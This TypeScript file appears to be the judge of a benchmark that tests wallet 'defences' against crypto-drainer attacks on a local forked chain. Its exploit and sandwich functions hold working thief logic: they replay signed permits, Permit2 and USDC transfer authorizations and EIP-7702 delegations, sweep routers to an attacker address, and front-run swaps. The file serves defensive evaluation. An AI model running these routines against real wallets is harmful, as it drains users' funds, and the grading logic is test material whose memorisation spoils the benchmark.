// The judge. Local cases: executes what a defence allowed on a chain with the real contracts, then lets the thief use
// everything they got (allowances, signatures, tokens lying in routers, a replaced account code, a sandwich), and
// measures the wallet's loss beyond what the owner wanted to pay. Real cases: reads what the chain recorded.
// It never sees a defence's reasons, and nothing in a case file tells it the answer.
import { encodeFunctionData, erc20Abi, parseAbi, parseSignature, type Hex } from "viem";
import { ACCOUNT_7702, DAI, EVIL, NFT, NFT_ID, openWorld, owner, PEPE, PERMIT2, SHOP, thief, TOKENS, USDC, V2_ROUTER, V3_ROUTER, V3_ROUTER02, WALLET, WETH, type Snapshot } from "../world/world.js";
import * as U from "../world/universal.js";
import { DRAINER, intent, LOOKALIKE, ROUTERS, type LocalCase } from "./local-cases.js";
import type { Case, Env, Request } from "./types.js";
import type { Defence } from "./defences.js";

// paid: what each watched address gained, per asset; outflow: the market value of everything the wallet's balances lost
export interface Harm { gained: { to: string; worth: bigint }[]; granted: string[]; lost: bigint; control: string[]; paid: { to: string; asset: string; amount: bigint }[]; outflow: bigint }
export interface Outcome { harmful: boolean; allowed: boolean[]; lost: string }
const enc = (sig: string, args: any[]) => encodeFunctionData({ abi: parseAbi([sig] as any) as any, args } as any), T = Object.keys(TOKENS), far = 10n ** 10n;

export async function openJudge(port = 8570) {
  const w = await openWorld(port, new URL("../world/world-state.json.gz", import.meta.url)), unit: Record<string, bigint> = { [USDC]: 10n ** 6n, [DAI]: 10n ** 18n, [WETH]: 10n ** 15n }, table: Record<string, bigint> = {};
  for (const a of T) for (const b of T) if (a !== b) { const path = a === WETH || b === WETH ? [a, b] : [a, WETH, b]; table[a + b] = (await w.read(V2_ROUTER, "getAmountsOut", [unit[a], path])).at(-1) * 1000n / 997n; }
  const rate = (a: string, b: string, n: bigint) => { const x = a === "native" ? WETH : a, y = b === "native" ? WETH : b; return x === y ? n : n * table[x + y] / unit[x]; };
  const worth = (s: Snapshot, who: string) => s.eth[who] + T.reduce((n, t) => n + rate(t, WETH, s.tokens[who][t]), 0n), watched = [EVIL, SHOP, LOOKALIKE, ...ROUTERS];
  await w.rpc("anvil_setCode", [DRAINER, await w.pub.getCode({ address: V3_ROUTER02 })]);                          // a contract that hands out whatever it holds
  for (const t of T) { await w.run({ to: PERMIT2, data: enc("function approve(address t, address s, uint160 n, uint48 e)", [t, U.UNIVERSAL, 1n << 100n, 2 ** 47]) }); for (const s of [...ROUTERS, PERMIT2]) await w.run({ to: t, data: enc("function approve(address a, uint256 n)", [s, 1n << 94n]) }); }
  const nonce = (a: string) => w.pub.getTransactionCount({ address: a as Hex }), envOf = (s: Snapshot): Env => ({ wallet: WALLET, chainId: 1, nativeBalance: s.eth[WALLET], tokenBalances: { ...s.tokens[WALLET] }, nfts: [NFT] });

  const grantsOf = (a: Snapshot, b: Snapshot) => [...new Set([...Object.keys(b.allowances).filter(k => b.allowances[k] > a.allowances[k]).map(k => k.split(":").at(-1)!), ...Object.keys(b.operators).filter(k => b.operators[k] && !a.operators[k]), ...(b.nftApproved !== a.nftApproved && BigInt(b.nftApproved) ? [b.nftApproved] : []), ...(b.nftOwner !== a.nftOwner ? [b.nftOwner] : []), ...(b.pepeOwner !== a.pepeOwner ? [b.pepeOwner] : []), ...(b.code !== a.code && b.code.startsWith("0xef0100") ? ["0x" + b.code.slice(8)] : [])])];
  async function send(r: Request): Promise<void> {
    if (r.kind !== "tx") return;
    const authorizationList = r.tx.authorizationList ? await Promise.all(r.tx.authorizationList.map(async a => owner.signAuthorization({ address: a.address as Hex, chainId: a.chainId, nonce: await nonce(WALLET) + 1 }))) : undefined;
    if (r.tx.gasPrice != null) { const h = await w.client(owner).sendTransaction({ to: r.tx.to as Hex, value: r.tx.value, data: r.tx.data as Hex, gas: r.tx.gas, gasPrice: r.tx.gasPrice } as any); await w.pub.waitForTransactionReceipt({ hash: h }); return; }
    await w.run({ ...r.tx, authorizationList }).catch(() => false);
  }
  const by = (to: string, data: string) => w.run({ to, data }, thief).catch(() => false);
  async function exploit(signed: Request[]) {
    for (const r of signed) {
      if (r.kind === "authorization") { const a = await owner.signAuthorization({ address: r.authorization.address as Hex, chainId: r.authorization.chainId, nonce: await nonce(WALLET) }); await w.run({ to: WALLET, authorizationList: [a] }, thief).catch(() => false); }
      const typed = r.kind === "typed" ? r.typed : null; if (!typed && r.kind !== "hash") continue;
      const sig = r.kind === "hash" ? await owner.sign({ hash: r.hash as Hex }) : await owner.signTypedData(typed as any), { r: R, s: S, yParity } = parseSignature(sig), v = 27 + yParity!, m = typed?.message;
      const permit = (n: bigint) => by(USDC, enc("function permit(address o, address s, uint256 n, uint256 d, uint8 v, bytes32 r, bytes32 t)", [WALLET, EVIL, n, far, v, R, S]));
      if (r.kind === "hash") for (const n of [100n * 10n ** 6n, 10_000n * 10n ** 6n, (1n << 256n) - 1n]) await permit(n);      // the thief knows which message they had hashed
      else if (typed!.primaryType === "Permit" && String(typed!.domain?.verifyingContract).toLowerCase() === DAI) await by(DAI, enc("function permit(address h, address s, uint256 n, uint256 e, bool a, uint8 v, bytes32 r, bytes32 t)", [m.holder, m.spender, m.nonce, m.expiry, m.allowed, v, R, S]));
      else if (typed!.primaryType === "Permit") await permit(m.value);
      else if (typed!.primaryType === "PermitSingle") await by(PERMIT2, enc("function permit(address o, ((address token, uint160 amount, uint48 expiration, uint48 nonce) details, address spender, uint256 sigDeadline) p, bytes g)", [WALLET, m, sig]));
      else if (typed!.primaryType === "PermitTransferFrom") await by(PERMIT2, enc("function permitTransferFrom(((address token, uint256 amount) permitted, uint256 nonce, uint256 deadline) p, (address to, uint256 n) t, address o, bytes g)", [m, { to: EVIL, n: m.permitted.amount < 10_000n * 10n ** 6n ? m.permitted.amount : 10_000n * 10n ** 6n }, WALLET, sig]));
      else if (typed!.primaryType === "PermitBatch") await by(PERMIT2, enc("function permit(address o, ((address token, uint160 amount, uint48 expiration, uint48 nonce)[] details, address spender, uint256 sigDeadline) p, bytes g)", [WALLET, m, sig]));
      else if (typed!.primaryType === "PermitBatchTransferFrom") await by(PERMIT2, enc("function permitTransferFrom(((address token, uint256 amount)[] permitted, uint256 nonce, uint256 deadline) p, (address to, uint256 n)[] t, address o, bytes g)", [m, m.permitted.map((x: any) => ({ to: EVIL, n: x.amount })), WALLET, sig]));
      else if (typed!.primaryType === "TransferWithAuthorization") await by(USDC, enc("function transferWithAuthorization(address a, address b, uint256 n, uint256 x, uint256 y, bytes32 z, uint8 v, bytes32 r, bytes32 s)", [WALLET, m.to, m.value, 0n, far, m.nonce, v, R, S]));
    }
    for (const t of T) {
      for (const r of [V3_ROUTER02, V3_ROUTER, WALLET]) await by(r, enc("function sweepToken(address t, uint256 m, address to)", [t, 0n, EVIL]));
      await by(U.UNIVERSAL, U.execute([U.sweep(t, EVIL, 0n)]).data);
      const held = await w.read(t, "balanceOf", [WALLET]), open = await w.read(t, "allowance", [WALLET, EVIL]), least = (a: bigint, b: bigint) => a < b ? a : b;
      if (open) await by(t, encodeFunctionData({ abi: erc20Abi, functionName: "transferFrom", args: [WALLET, EVIL as Hex, least(open, held)] }));
      const p2 = (await w.look([EVIL])).allowances[`permit2:${t}:${EVIL}`]; if (p2) await by(PERMIT2, enc("function transferFrom(address a, address b, uint160 n, address t)", [WALLET, EVIL, least(p2, least(await w.read(t, "balanceOf", [WALLET]), await w.read(t, "allowance", [WALLET, PERMIT2]))), t]));
    }
    for (const r of [V3_ROUTER02, V3_ROUTER, WALLET]) { await by(r, enc("function unwrapWETH9(uint256 m, address to)", [0n, EVIL])); await by(r, enc("function refundETH()", [])); }
    await by(U.UNIVERSAL, U.execute([U.sweep(U.ETH, EVIL, 0n)]).data); await by(U.UNIVERSAL, U.execute([U.unwrap(EVIL, 0n)]).data);
    await by(NFT, enc("function transferFrom(address a, address b, uint256 id)", [WALLET, EVIL, NFT_ID]));
  }
  // The thief pushes the pool price before the swap and takes the difference after it.
  async function sandwich(victim: () => Promise<void>) {
    const path = (a: string, b: string) => enc("function swapExactTokensForTokens(uint256 a, uint256 b, address[] p, address to, uint256 d)", [0n, 0n, [a, b], EVIL, far]), fund = 2_000_000n * 10n ** 6n;
    const { keccak256, encodeAbiParameters, parseAbiParameters } = await import("viem");
    await w.rpc("anvil_setStorageAt", [USDC, keccak256(encodeAbiParameters(parseAbiParameters("address, uint256"), [EVIL, 9n])), "0x" + fund.toString(16).padStart(64, "0")]);
    for (const t of [USDC, WETH]) await by(t, enc("function approve(address a, uint256 n)", [V2_ROUTER, (1n << 256n) - 1n]));
    const trade = async (a: string, b: string) => { const n = await w.read(a, "balanceOf", [EVIL]); await by(V2_ROUTER, path(a, b).replace("0".repeat(64), n.toString(16).padStart(64, "0"))); };
    await trade(USDC, WETH); await victim(); await trade(WETH, USDC);
    const left = await w.read(USDC, "balanceOf", [EVIL]); await w.rpc("anvil_setStorageAt", [USDC, keccak256(encodeAbiParameters(parseAbiParameters("address, uint256"), [EVIL, 9n])), "0x" + (left > fund ? left - fund : 0n).toString(16).padStart(64, "0")]);
  }
  const want = intent(rate); let first: Env;
  // A case that names what the owner wanted to pay gives it as invoices of the shop, to every defence alike (2026-12-28)
  const intentOf = (c: LocalCase) => c.due.length ? { ...want, invoices: c.due.map(x => ({ payee: SHOP, asset: x.asset, amount: x.amount })) } : want;
  async function local(c: LocalCase, d: Defence): Promise<Outcome> {
    return w.isolated(async () => {
      if (c.smart) await w.rpc("anvil_setCode", [WALLET, "0xef0100" + ACCOUNT_7702.slice(2)]);
      const start = await w.look(watched), session = d.open(intentOf(c)), allowed: boolean[] = [], signed: Request[] = [];
      for (const r of c.requests) {
        const now = await w.look(watched); if (r === c.requests[0]) first = envOf(now);
        const effects = () => w.isolated(async () => { await send(r); const b = await w.look(watched), assets = ["native", ...T], held = (s: Snapshot, who: string, a: string) => a === "native" ? s.eth[who] : s.tokens[who][a];
          return { gained: watched.map(to => ({ to, worth: worth(b, to) - worth(now, to) })).filter(g => g.worth > 0n), granted: grantsOf(now, b), lost: worth(now, WALLET) - worth(b, WALLET), control: [],
            paid: watched.flatMap(to => assets.map(asset => ({ to, asset, amount: held(b, to, asset) - held(now, to, asset) }))).filter(p => p.amount > 0n),
            outflow: assets.reduce((n, a) => { const d = held(now, WALLET, a) - held(b, WALLET, a); return d > 0n ? n + rate(a, WETH, d) : n; }, 0n) }; });
        const ok = await session(r, envOf(now), effects); allowed.push(ok); if (!ok) continue;
        signed.push(r); if (c.sandwich && !d.private) await sandwich(() => send(r)); else await send(r);       // sent privately: no bot sees it
      }
      await exploit(signed);
      const end = await w.look(watched), due = c.due.reduce((n, x) => n + rate(x.asset, WETH, x.amount), 0n), lost = worth(start, WALLET) - worth(end, WALLET) - due, control = end.nftOwner !== WALLET || end.pepeOwner !== WALLET || ![start.code, "0x"].includes(end.code);
      const swapCost = c.sandwich ? worth(start, WALLET) / 100n : worth(start, WALLET) / 2000n;              // price impact and pool fees are not harm
      return { harmful: control || lost > (c.technique.startsWith("swap") ? swapCost : 10n ** 12n), allowed, lost: lost.toString() };
    });
  }
  return { rate, local, lastEnv: () => first, stop: w.stop };
}

// In a trade the pool is the one that gains, and a simulator can tell that from the token that came back.
// A real transaction already happened: if the defence would have signed it, the recorded effects are the outcome.
export async function recorded(c: Case, d: Defence): Promise<Outcome> {
  const session = d.open(c.intent), traded = c.klass === "benign" && c.intent.quotes.length > 0, e: Harm = { gained: traded ? [] : c.recorded!.outflows.map(o => ({ to: o.to, worth: o.amount })), granted: c.recorded!.grants.map(g => g.to), lost: 0n, control: [], paid: traded ? [] : c.recorded!.outflows.map(o => ({ to: o.to, asset: o.asset, amount: o.amount })), outflow: 0n }, allowed: boolean[] = [];
  for (const r of c.requests) allowed.push(await session(r, c.env, async () => e));
  return { harmful: allowed.some(Boolean) && (e.gained.length > 0 || e.granted.length > 0), allowed, lost: "" };
}
